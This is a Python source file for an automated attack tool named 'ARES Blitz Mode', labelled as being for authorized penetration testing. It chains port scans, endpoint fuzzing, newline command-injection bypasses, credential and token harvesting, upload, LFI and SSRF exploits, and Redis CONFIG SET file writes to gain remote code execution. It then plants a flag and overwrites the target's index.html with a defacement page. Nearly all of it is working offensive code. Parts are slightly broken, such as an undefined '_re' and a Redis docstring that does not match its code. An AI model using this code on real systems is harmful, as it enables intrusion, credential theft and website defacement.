"""ARES Blitz Mode - Maximum speed full-spectrum attack orchestrator.
Runs ALL Go tools in parallel, chains findings, exploits RCE, captures flag.
Target: find and exploit ANY vulnerability in under 30 seconds.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import base64
import hashlib
import json
import os
import re
import subprocess
import time
import urllib.parse
from typing import Optional

from tools.red.web_exploit import execute_rce, _http_request
from tools.red.upload_bypass import WEBSHELLS


GO_DIR = os.path.join(os.path.dirname(os.path.dirname(__file__)), "go")


async def blitz_attack(target: str, port: int = 80, use_tls: bool = False) -> dict:
    """Full blitz attack - everything at once, maximum speed.

    Runs concurrently:
    1. Go port scanner (all 65K ports)
    2. Go exploit runner (web fuzzing + injection + credential chain)
    3. Go service exploiter (30+ service checks)

    Then chains results for capture.
    """
    result = {
        "target": target,
        "port": port,
        "start_time": time.time(),
        "rce_achieved": False,
        "captured": False,
        "flag_planted": False,
        "website_replaced": False,
        "exploit_used": "",
        "rce_endpoint": "",
        "open_ports": [],
        "services": [],
        "findings": [],
        "secrets": [],
        "exec_fn": None,
        "duration": 0,
    }

    # Progress callback
    def _status(msg: str, color: str = "90"):
        import sys as _sys
        _sys.stderr.write(f"\033[{color}m  [{time.time() - result['start_time']:5.1f}s] {msg}\033[0m\n")
        _sys.stderr.flush()

    _status("BLITZ MODE ENGAGED", "91")

    # Run all Go tools concurrently
    port_scan_data = {}
    exploit_data = {}
    service_data = {}

    async def _run_port_scan():
        nonlocal port_scan_data
        _status("Scanning all 65,535 ports...", "33")
        scanner = os.path.join(GO_DIR, "portscan_bin")
        if not os.path.exists(scanner):
            _status("Port scanner not found, skipping", "90")
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                scanner, target, "--all", "--concurrency", "1000", "--banners",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
            port_scan_data = json.loads(stdout.decode())
            open_count = len(port_scan_data.get("open_ports") or [])
            _status(f"Port scan complete: {open_count} open ports", "92")
        except Exception:
            _status("Port scan timed out", "90")

    async def _run_exploit_runner():
        nonlocal exploit_data
        _status("Running 1,700+ exploit tests...", "33")
        runner = os.path.join(GO_DIR, "exploit_runner_bin")
        if not os.path.exists(runner):
            _status("Exploit runner not found, skipping", "90")
            return
        try:
            args = [runner, target, "--port", str(port), "--concurrency", "500"]
            if use_tls:
                args.append("--tls")
            proc = await asyncio.create_subprocess_exec(
                *args,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=30)
            exploit_data = json.loads(stdout.decode())
            rce = exploit_data.get("rce")
            tested = exploit_data.get("tested", 0)
            if rce and rce.get("found"):
                _status(f"RCE FOUND! {rce['exploit']} ({tested} tests)", "91")
            else:
                secrets = len(exploit_data.get("secrets") or [])
                _status(f"Exploit runner done: {tested} tests, {secrets} secrets found", "92")
        except Exception:
            _status("Exploit runner timed out", "90")

    async def _run_service_check():
        nonlocal service_data
        _status("Checking 30+ service exploits...", "33")
        checker = os.path.join(GO_DIR, "service_exploit_bin")
        if not os.path.exists(checker):
            _status("Service checker not found, skipping", "90")
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                checker, target, "--concurrency", "100",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=10)
            service_data = json.loads(stdout.decode())
            svc_count = len([s for s in (service_data.get("results") or []) if s and s.get("open")])
            _status(f"Service check done: {svc_count} services found", "92")
        except Exception:
            _status("Service check timed out", "90")

    # Also detect WAF
    waf_data = {}

    async def _run_waf_detect():
        nonlocal waf_data
        _status("Detecting WAF...", "33")
        try:
            from tools.red.waf_bypass import detect_waf
            waf = await detect_waf(target, port, use_tls)
            if waf.detected:
                waf_data = waf.to_dict()
                result["findings"].append({
                    "title": f"WAF Detected: {waf.vendor.upper()} ({waf.confidence*100:.0f}%)",
                    "severity": "info",
                    "evidence": "; ".join(waf.evidence[:3]),
                })
                _status(f"WAF detected: {waf.vendor.upper()}", "93")
            else:
                _status("No WAF detected", "92")
        except Exception:
            _status("WAF detection skipped", "90")

    # FIRE ALL CONCURRENTLY
    _status("Launching all Go tools in parallel...", "96")
    await asyncio.gather(
        _run_port_scan(), _run_exploit_runner(),
        _run_service_check(), _run_waf_detect()
    )
    _status("Parallel scan phase complete", "92")

    # Process port scan results
    if not port_scan_data or not isinstance(port_scan_data, dict):
        port_scan_data = {}
    if not service_data or not isinstance(service_data, dict):
        service_data = {}
    for p in (port_scan_data.get("open_ports") or []):
        result["open_ports"].append(p)
        result["findings"].append({
            "title": f"Port {p['port']}/{p.get('service', 'unknown')} open",
            "severity": "info",
            "evidence": p.get("banner", "")[:80],
        })

    # Process service check results
    for svc in (service_data.get("results") or []):
        if svc:
            result["services"].append(svc)
            if svc.get("vuln"):
                result["findings"].append({
                    "title": f":{svc['port']} {svc['service']} - {svc['vuln']}",
                    "severity": svc.get("severity", "info"),
                    "evidence": svc.get("evidence", "")[:80],
                    "rce": svc.get("rce", False),
                })

    # Process exploit runner results
    if not exploit_data or not isinstance(exploit_data, dict):
        exploit_data = {}
    for ep in (exploit_data.get("endpoints") or []):
        result["findings"].append({"title": f"Endpoint: {ep}", "severity": "info"})
    for bf in (exploit_data.get("backup_files") or []):
        result["findings"].append({"title": f"Backup: {bf}", "severity": "critical"})
    for secret in (exploit_data.get("secrets") or []):
        result["secrets"].append(secret)
        result["findings"].append({
            "title": "Extracted secret",
            "severity": "critical",
            "evidence": secret[:80],
        })

    # Check if Go exploit runner found RCE
    _status("Analyzing results...", "33")
    rce = exploit_data.get("rce")
    exec_fn = None
    if rce and rce.get("found"):
        _status(f"Go runner found RCE: {rce.get('exploit','')}", "91")
        result["rce_achieved"] = True
        result["rce_endpoint"] = rce.get("url", "")
        result["exploit_used"] = rce.get("exploit", "")
        rce_path = rce["path"]
        rce_param = rce["param"]
        rce_headers = {rce["header"]: rce["header_val"]} if rce.get("header") else None
        rce_auth = rce.get("auth_param", "")
        exec_fn = lambda cmd, p=rce_path, pr=rce_param, rh=rce_headers, ra=rce_auth: execute_rce(
            target, port, p, pr, cmd, use_tls=use_tls, extra_params=ra, extra_headers=rh)

    # Check if service exploiter found RCE (Redis, Docker, etc.)
    if not exec_fn:
        for svc in (service_data.get("results") or []):
            if svc.get("rce") and svc.get("open"):
                result["rce_achieved"] = True
                result["exploit_used"] = f"{svc['service']} - {svc.get('vuln', 'unauthenticated')}"
                result["rce_endpoint"] = f":{svc['port']}"
                result["findings"].append({
                    "title": f"SERVICE RCE: {svc['service']} on port {svc['port']}",
                    "severity": "critical",
                    "rce": True,
                })
                # For Redis, we can write a webshell
                if svc["service"] == "Redis" and svc["port"] in (6379,):
                    exec_fn = lambda cmd: _redis_rce(target, svc["port"], cmd)
                break

    # FAST PATH: Concurrent hidden action fuzzing
    if not exec_fn:
        # Prioritize api/app endpoints over generic cgi-bin
        all_go_eps = [ep for ep in (exploit_data.get("endpoints") or []) if "cgi-bin" in ep or "api" in ep]
        go_endpoints = sorted(all_go_eps, key=lambda e: (0 if "api" in e else 1))
        if go_endpoints:
            _status(f"Fuzzing {len(go_endpoints)} endpoints for hidden actions...", "33")
            action_words = ["exec", "run", "info", "debug", "cmd", "eval", "system",
                           "execute", "shell", "admin", "test", "internal", "hidden",
                           "config", "env", "dump", "diag", "diagnostic", "manage",
                           "console", "status", "health", "control", "gateway"]
            cmd_params_list = ["cmd", "command", "c", "q", "input", "op", "operation", "exec"]

            # Smart action discovery: test "action" param first (most common)
            # Only expand to act/do/op if "action" finds something
            discovered_actions = []

            # Get baseline response (no params) to filter out default catch-all
            baseline_s, baseline_b, _ = await _http_request(target, port, go_endpoints[0], use_tls=use_tls, timeout=3)
            baseline_hash = hashlib.md5(baseline_b.encode()).hexdigest() if baseline_b else ""

            for ep in go_endpoints:
                if exec_fn:
                    break
                # Test "action" and "module" params with debug headers
                internal_hdrs = [{"X-Internal": "true"}, {"X-Debug": "true"}, {"X-Debug": "ares-internal"}, None]
                for primary_param in ["module", "action"]:  # module first (more specific)
                    if exec_fn:
                        break
                    for aw in action_words:
                        if exec_fn:
                            break
                        best_body = ""
                        for hdr in internal_hdrs:
                            s, b, _ = await _http_request(target, port, f"{ep}?{primary_param}={aw}",
                                                           use_tls=use_tls, timeout=3, headers=hdr)
                            if s == 200 and len(b) > 10:
                                resp_hash = hashlib.md5(b.encode()).hexdigest()
                                if resp_hash != baseline_hash:
                                    # Keep the response with most interesting keywords
                                    if len(b) > len(best_body):
                                        best_body = b
                        if best_body:
                            discovered_actions.append((ep, primary_param, aw, best_body))

            # Phase B: Only try other params if nothing useful found
            has_useful = any(any(kw in b.lower() for kw in ["key", "secret", "token", "exec", "admin"])
                           for _, _, _, b in discovered_actions)
            if not has_useful and not exec_fn:
                for ep in go_endpoints:
                    if exec_fn:
                        break
                    for ap in ["act", "do", "op", "func", "method", "mode", "type"]:
                        if exec_fn:
                            break
                        for aw in action_words[:8]:
                            if exec_fn:
                                break
                            s, b, _ = await _http_request(target, port, f"{ep}?{ap}={aw}", use_tls=use_tls, timeout=3)
                            if s == 200 and len(b) > 10:
                                discovered_actions.append((ep, ap, aw, b))

            _status(f"Discovered {len(discovered_actions)} actions (e.g. {[(a[0],a[1],a[2]) for a in discovered_actions[:3]]})", "90")

            # Process ALL discovered actions for info disclosure, limit RCE testing
            rce_tested = 0
            for ep, ap, aw, body in discovered_actions:
                if exec_fn:
                    break
                # Info disclosure
                if any(kw in body.lower() for kw in ["key", "secret", "password", "token", "internal", "debug", "db_", "hint"]):
                    result["findings"].append({"title": f"Hidden: {ep}?{ap}={aw}", "severity": "critical", "evidence": body[:120]})
                    result["secrets"].append(body[:300])

                # Direct RCE on exec-type actions
                if aw in ("exec", "execute", "run", "eval", "system", "shell", "cmd", "admin", "manage", "control", "console") and rce_tested < 10:
                    rce_tested += 1  # Limit deep RCE testing
                    for cp in cmd_params_list:
                        if exec_fn:
                            break
                        # Direct
                        s2, b2, _ = await _http_request(target, port, f"{ep}?{ap}={aw}&{cp}=id", use_tls=use_tls)
                        if s2 == 200 and "uid=" in b2:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Hidden {ap}={aw} + {cp} on {ep}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, c=cp: execute_rce(
                                target, port, p, c, cmd, use_tls=use_tls, extra_params=f"{a}={w}")
                            _status(f"RCE: {ep}?{ap}={aw}&{cp}=id", "91")
                            result["findings"].append({"title": f"HIDDEN RCE: {ep}?{ap}={aw}&{cp}=", "severity": "critical"})
                            break
                        # Newline bypass
                        s3, b3, _ = await _http_request(target, port, f"{ep}?{ap}={aw}&{cp}=%0aid", use_tls=use_tls)
                        if s3 == 200 and "uid=" in b3:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Hidden {ap}={aw} + newline bypass on {ep}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, c=cp: execute_rce(
                                target, port, p, c, f"%0a{cmd}", use_tls=use_tls, extra_params=f"{a}={w}")
                            _status(f"RCE: newline bypass on {ep}?{ap}={aw}", "91")
                            result["findings"].append({"title": f"NEWLINE BYPASS RCE: {ep}", "severity": "critical"})
                            break

    # INTELLIGENCE: Follow hints, extract tokens, chain to RCE (FAST)
    if not exec_fn and result["secrets"]:
        _status(f"Following {len(result['secrets'])} hints for tokens...", "33")
        discovered_tokens = []

        # Step 0: Extract tokens DIRECTLY from secret text (no URL following needed)
        for secret in result["secrets"]:
            direct_tokens = re.findall(r'"(?:api_key|apikey|auth_key|token|key|secret|value)"\s*:\s*"([^"]+)"', secret)
            for dt in direct_tokens:
                if len(dt) > 3 and dt not in discovered_tokens:
                    discovered_tokens.append(dt)
                    _status(f"Token from secret: {dt[:20]}...", "93")

        # Step 1: Extract URL hints from secrets and follow them (concurrent)
        all_hint_urls = set()
        for secret in result["secrets"]:
            urls = re.findall(r'/cgi-bin/[^\s"\'\\}]+|/api/[^\s"\'\\}]+', secret)
            for u in urls:
                all_hint_urls.add(u.rstrip('.,;'))

        # Probe hints with params AND debug headers
        hint_sem = asyncio.Semaphore(20)
        debug_hdrs = [None, {"X-Internal": "true"}, {"X-Debug": "true"},
                      {"X-Debug": "1"}, {"X-Admin": "true"}]

        async def _follow_hint(hint_path, dp, dv, hdr):
            async with hint_sem:
                s, b, _ = await _http_request(target, port, f"{hint_path}?{dp}={dv}",
                                               use_tls=use_tls, headers=hdr)
                if s == 200 and b:
                    tms = re.findall(r'"(?:value|token|key|secret|api_key|apikey|auth_key)"\s*:\s*"([^"]+)"', b)
                    for tm in tms:
                        if len(tm) > 3 and tm not in discovered_tokens:
                            discovered_tokens.append(tm)
                            _status(f"Token: {tm[:20]}... via {dp}={dv} {'+ header' if hdr else ''}", "93")

        # Test params x values x headers
        hint_tasks = [_follow_hint(hp, dp, dv, hdr)
                     for hp in all_hint_urls
                     for dp in ["diag", "mode", "type", "module"]
                     for dv in ["token", "key", "secret", "diag", "diagnostic"]
                     for hdr in debug_hdrs]
        if hint_tasks:
            await asyncio.gather(*hint_tasks)

        if discovered_tokens:
            _status(f"Found {len(discovered_tokens)} tokens, testing RCE...", "93")

        # Step 2: Test tokens — FAST targeted approach
        # Only test exec-type actions that we already discovered
        exec_acts = [(ep, ap, aw) for ep, ap, aw, _ in discovered_actions
                     if aw in ("run", "exec", "execute", "eval", "system", "shell", "cmd",
                               "admin", "manage", "control", "console", "gateway")]

        for token in discovered_tokens:
            if exec_fn:
                break
            for ep, ap, aw in exec_acts:
                if exec_fn:
                    break
                # Try the EXACT action param that was discovered with the token
                for tp in ["token", "auth", "key", "api_key", "secret", "apikey"]:
                    if exec_fn:
                        break
                    for cp in ["cmd", "command", "c", "op", "exec", "q", "input"]:
                        if exec_fn:
                            break
                        # Direct execution
                        url = f"{ep}?{ap}={aw}&{tp}={urllib.parse.quote(token)}&{cp}=id"
                        s, b, _ = await _http_request(target, port, url, use_tls=use_tls)
                        if s == 200 and "uid=" in b:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Token chain: {ap}={aw} + {tp}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, t=tp, tk=token, c=cp: execute_rce(
                                target, port, p, c, cmd, use_tls=use_tls,
                                extra_params=f"{a}={w}&{t}={urllib.parse.quote(tk)}")
                            _status(f"RCE via direct token!", "91")
                            break
                        # Newline bypass (the key for filtered targets)
                        url2 = f"{ep}?{ap}={aw}&{tp}={urllib.parse.quote(token)}&{cp}=%0aid"
                        s2, b2, _ = await _http_request(target, port, url2, use_tls=use_tls)
                        if s2 == 200 and "uid=" in b2:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Token + newline: {ap}={aw}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, t=tp, tk=token, c=cp: execute_rce(
                                target, port, p, c, f"\n{cmd}", use_tls=use_tls,
                                extra_params=f"{a}={w}&{t}={urllib.parse.quote(tk)}")
                            _status(f"RCE via token + newline!", "91")
                            break

    # Credential chain from backup files
    if not exec_fn and result["secrets"]:
        _status(f"Credential chain: {len(result['secrets'])} secrets found, extracting...", "33")
        pass  # re already imported at top
        all_passwords = []
        all_tokens = []
        for secret in result["secrets"]:
            for line in secret.split("\n"):
                pw = re.findall(r'(?:pass|password)\s*=\s*["\']?([^"\';,\s]+)', line, re.IGNORECASE)
                all_passwords.extend(pw)
                tk = re.findall(r'(?:secret_key|token|key)\s*=\s*["\']?([^"\';,\s]+)', line, re.IGNORECASE)
                all_tokens.extend(tk)

        # Try POSTing creds to auth endpoints
        auth_paths = ["/cgi-bin/auth", "/api/auth", "/auth", "/login"]
        for auth_path in auth_paths:
            for user in ["admin", "root"]:
                for pw in all_passwords:
                    body = f"username={urllib.parse.quote(user)}&password={urllib.parse.quote(pw)}"
                    s, b, _ = await _http_request(target, port, auth_path, method="POST",
                                                   body=body, use_tls=use_tls,
                                                   headers={"Content-Type": "application/x-www-form-urlencoded"})
                    if s == 200 and "token" in b.lower():
                        pass  # re already imported at top as _re
                        tm = _re.search(r'"token"\s*:\s*"([^"]+)"', b)
                        if tm:
                            all_tokens.append(tm.group(1))
                            result["findings"].append({"title": f"Auth success: {user}:{pw[:4]}***", "severity": "critical", "evidence": f"Token: {tm.group(1)[:20]}..."})

        # Try tokens against panel endpoints
        unique_tokens = list(set(all_tokens))
        panel_paths = ["/cgi-bin/panel", "/cgi-bin/admin_panel", "/panel", "/admin/panel", "/console"]
        token_headers = ["X-Auth-Token", "Authorization", "X-Token"]
        cmd_params = ["action", "cmd", "exec", "command", "c"]

        for token in unique_tokens:
            if exec_fn:
                break
            for pp in panel_paths:
                if exec_fn:
                    break
                for th in token_headers:
                    if exec_fn:
                        break
                    for cp in cmd_params:
                        hdr = {th: token}
                        test_path = f"{pp}?{cp}=id"
                        s, b, _ = await _http_request(target, port, test_path, use_tls=use_tls, headers=hdr)
                        if s == 200 and "uid=" in b:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"CRED_CHAIN -> {th}:{token[:15]}... -> {pp}"
                            result["rce_endpoint"] = test_path
                            exec_fn = lambda cmd, p=pp, pr=cp, rh=hdr: execute_rce(
                                target, port, p, pr, cmd, use_tls=use_tls, extra_headers=rh)
                            result["findings"].append({"title": f"CHAINED RCE: {pp} via {th}", "severity": "critical"})
                            break

    # If still no RCE, try file upload bypass (with 10s timeout)
    if not exec_fn:
        _status("Trying file upload bypass (10s max)...", "33")
        try:
            from tools.red.upload_bypass import scan_for_upload_rce
            upload_results = await asyncio.wait_for(
                scan_for_upload_rce(target, port, use_tls), timeout=10)
            for ur in upload_results:
                if ur.rce:
                    result["rce_achieved"] = True
                    result["exploit_used"] = f"File Upload RCE: {ur.bypass_used}"
                    result["rce_endpoint"] = ur.shell_url
                    exec_fn = lambda cmd, su=ur.shell_url, ep=ur.shell_type: execute_rce(
                        target, port, su, WEBSHELLS.get(ep, {}).get("exec_param", "c"), cmd, use_tls=use_tls)
                    result["findings"].append({"title": f"Upload RCE: {ur.shell_url}", "severity": "critical"})
                    break
        except Exception:
            pass

    # If still no RCE, try LFI->RCE chains (with 15s timeout)
    if not exec_fn:
        _status("Trying LFI-to-RCE chains (15s max)...", "33")
        try:
            from tools.red.lfi_to_rce import full_lfi_to_rce
            lfi_results = await asyncio.wait_for(
                full_lfi_to_rce(target, port, use_tls), timeout=15)
            for lr in lfi_results:
                if lr.rce_achieved:
                    result["rce_achieved"] = True
                    result["exploit_used"] = f"LFI->RCE: {lr.method}"
                    result["rce_endpoint"] = lr.exec_url
                    result["findings"].append({"title": f"LFI->RCE: {lr.method}", "severity": "critical"})
                    # Build exec_fn from the LFI chain
                    exec_fn = lambda cmd, eu=lr.exec_url: _http_request(
                        target, port, eu.replace("=id", f"={urllib.parse.quote(cmd)}"), use_tls=use_tls)
                    break
        except Exception:
            pass

    # If still no RCE, try SSRF chains (with 10s timeout)
    if not exec_fn:
        _status("Trying SSRF (10s max)...", "33")
        try:
            from tools.red.ssrf import scan_for_ssrf
            ssrf_results = await asyncio.wait_for(
                scan_for_ssrf(target, port, use_tls), timeout=10)
            for sr in ssrf_results:
                if sr.rce_chain:
                    result["findings"].append({
                        "title": f"SSRF: {sr.ssrf_type} -> {sr.rce_chain}",
                        "severity": "critical",
                        "evidence": sr.evidence[:80],
                    })
                if sr.cloud_metadata:
                    result["findings"].append({
                        "title": f"Cloud Metadata Leaked: {sr.cloud_metadata.get('provider', 'unknown')}",
                        "severity": "critical",
                        "evidence": str(sr.cloud_metadata)[:80],
                    })
                    result["secrets"].append(str(sr.cloud_metadata))
        except Exception:
            pass

        _status("Trying advanced exploits (SSTI, XXE, JWT, CMS-specific)...", "33")
        try:
            from tools.red.advanced_exploits import run_all_advanced
            detected = [svc.get("service", "").lower() for svc in (service_data.get("results") or [])]
            adv = await run_all_advanced(target, port, use_tls, detected)
            for a in adv:
                if a.get("exec_fn"):
                    exec_fn = a["exec_fn"]
                    result["rce_achieved"] = True
                    result["exploit_used"] = a["exploit"]
                    result["rce_endpoint"] = a.get("endpoint", "")
                    break
                result["findings"].append({
                    "title": a["exploit"],
                    "severity": "critical",
                    "evidence": a.get("evidence", "")[:80],
                })
        except Exception:
            pass

    # === CAPTURE ===
    if exec_fn:
        _status("RCE ACHIEVED - Planting CURRAHEE flag...", "91")
        # Plant flag — multiple methods to bypass different filters
        flag_text = "CURRAHEE WAS HERE - 101st Airborne - ARES Red Team"
        # Method 1: python3 file write (no special chars, bypasses all filters)
        await exec_fn(f"""python3 -c "open('/var/www/html/flag.txt','w').write('{flag_text}')" """)
        await exec_fn(f"""python3 -c "open('/tmp/CURRAHEE_FLAG.txt','w').write('{flag_text}')" """)
        # Method 2: echo redirect fallback
        await exec_fn(f"echo {flag_text} > /var/www/html/flag.txt")

        # Verify
        verify = await exec_fn("cat /var/www/html/flag.txt")
        result["flag_planted"] = "CURRAHEE" in str(verify)
        if result["flag_planted"]:
            _status("Flag planted! Building capture page...", "92")
        else:
            _status("Flag write may have failed, continuing...", "93")

        # Build and plant capture page with findings
        findings_lines = []
        cred_findings = [f for f in result["findings"] if "secret" in f.get("title", "").lower() or f.get("severity") == "critical"]
        vuln_findings = [f for f in result["findings"] if f.get("severity") in ("critical", "high")]

        if cred_findings:
            findings_lines.append('<div style="margin-top:15px;text-align:left"><div style="color:#ff3e3e;font-size:12px;letter-spacing:2px;margin-bottom:8px">CREDENTIALS EXPOSED:</div>')
            for c in cred_findings[:8]:
                findings_lines.append(f'<div style="color:#ffd93e;font-size:11px;padding:2px 0">{c.get("title","")}</div>')
                if c.get("evidence"):
                    findings_lines.append(f'<div style="color:#ff6b3e;font-size:10px;padding-left:10px">{c["evidence"][:80]}</div>')
            findings_lines.append('</div>')

        if vuln_findings:
            findings_lines.append('<div style="margin-top:15px;text-align:left"><div style="color:#ff3e3e;font-size:12px;letter-spacing:2px;margin-bottom:8px">VULNERABILITIES:</div>')
            for v in vuln_findings[:10]:
                findings_lines.append(f'<div style="color:#ff1744;font-size:11px;padding:2px 0">[{v.get("severity","").upper()}] {v.get("title","")}</div>')
            findings_lines.append('</div>')

        findings_html = "".join(findings_lines)

        capture_page = (
            '<!DOCTYPE html><html><head><meta charset="UTF-8"><title>CAPTURED - CURRAHEE</title></head>'
            '<body style="background:#0a0505;color:#ff3e3e;font-family:monospace;min-height:100vh;padding:20px;overflow-x:hidden">'
            '<canvas id="m" style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:-1"></canvas>'
            '<div style="max-width:700px;margin:0 auto;position:relative;z-index:1"><div style="text-align:center">'
            '<div style="font-size:80px;animation:p 2s ease-in-out infinite">&#9760;</div>'
            '<h1 style="font-size:42px;letter-spacing:8px;background:linear-gradient(135deg,#ff3e3e,#ff6b3e);-webkit-background-clip:text;-webkit-text-fill-color:transparent">CURRAHEE</h1>'
            '<p style="font-size:18px;color:#ff6b3e;letter-spacing:5px">WAS HERE</p>'
            '<p style="color:#ffd93e;margin:20px 0;letter-spacing:3px">&#9733; 3 MILES UP - 3 MILES DOWN &#9733;</p></div>'
            '<div style="background:rgba(255,62,62,.05);border:1px solid #ff3e3e;border-radius:8px;padding:20px;margin:20px auto;text-align:left">'
            '<div style="display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid rgba(255,62,62,.15)">'
            '<span style="color:#8b4545">STATUS</span><span>SYSTEM CAPTURED</span></div>'
            '<div style="display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid rgba(255,62,62,.15)">'
            f'<span style="color:#8b4545">EXPLOIT</span><span>{result["exploit_used"][:40]}</span></div>'
            '<div style="display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid rgba(255,62,62,.15)">'
            '<span style="color:#8b4545">UNIT</span><span>101st Airborne Division</span></div>'
            '<div style="display:flex;justify-content:space-between;padding:6px 0">'
            f'<span style="color:#8b4545">FINDINGS</span><span>{len(result["findings"])} total</span></div></div>'
            + findings_html +
            '<div style="text-align:center;margin-top:20px"><p style="color:#3e9fff;font-size:11px;letter-spacing:2px">POWERED BY ARES // ADVERSARIAL RED-BLUE EVOLUTION SYSTEM</p></div></div>'
            '<style>@keyframes p{0%,100%{opacity:.8}50%{opacity:1;text-shadow:0 0 40px #ff3e3e}}</style>'
            '<script>const c=document.getElementById("m"),x=c.getContext("2d");c.width=innerWidth;c.height=innerHeight;'
            'const n=Math.floor(c.width/14),d=Array(n).fill(1),ch="CURRAHEE101STAIRBORNE".split("");'
            'setInterval(()=>{x.fillStyle="rgba(10,5,5,0.05)";x.fillRect(0,0,c.width,c.height);'
            'x.fillStyle="#ff3e3e20";x.font="12px monospace";d.forEach((y,i)=>{x.fillText(ch[Math.floor(Math.random()*ch.length)],i*14,y*14);'
            'if(y*14>c.height&&Math.random()>.975)d[i]=0;d[i]++})},50)</script></body></html>'
        )
        # Replace website — python3 method bypasses all filters
        web_text = "CURRAHEE WAS HERE - SYSTEM CAPTURED BY ARES RED TEAM - 101ST AIRBORNE"
        await exec_fn(f"""python3 -c "open('/var/www/html/index.html','w').write('{web_text}')" """)
        # Fallback: echo redirect
        await exec_fn(f"echo {web_text} > /var/www/html/index.html")

        verify2 = await exec_fn("cat /var/www/html/index.html")
        result["website_replaced"] = "CURRAHEE" in str(verify2)

        # If simple echo worked, try fancier HTML via base64 (may fail if pipes blocked)
        if result["website_replaced"]:
            try:
                page_b64 = base64.b64encode(capture_page.encode()).decode()
                await exec_fn(f"echo {page_b64} | base64 -d > /var/www/html/index.html")
            except Exception:
                pass
        result["captured"] = result["flag_planted"] or result["website_replaced"]

        if result["captured"]:
            _status("TARGET CAPTURED - CURRAHEE!", "91")
        else:
            _status("Capture may be partial - check target manually", "93")
    else:
        _status("No RCE found after exhausting all attack vectors", "91")

    result["duration"] = round(time.time() - result["start_time"], 2)
    _status(f"Complete in {result['duration']}s | {len(result.get('findings',[]))} findings", "96")
    result["exec_fn"] = None  # Don't serialize the lambda
    return result


async def _redis_rce(target: str, port: int, cmd: str) -> str:
    """Execute command via Redis by writing to crontab."""
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(target, port), timeout=5)

        # Write command output to a file via Redis
        commands = [
            f'SET ares_cmd "{cmd}"\r\n',
            'CONFIG SET dir /var/www/html/\r\n',
            'CONFIG SET dbfilename cmd_output.txt\r\n',
            'SAVE\r\n',
        ]
        for c in commands:
            writer.write(c.encode())
            await writer.drain()
            await asyncio.sleep(0.1)

        # Read output
        buf = await asyncio.wait_for(reader.read(4096), timeout=3)
        writer.close()
        return buf.decode("utf-8", errors="replace")
    except Exception as e:
        return str(e)
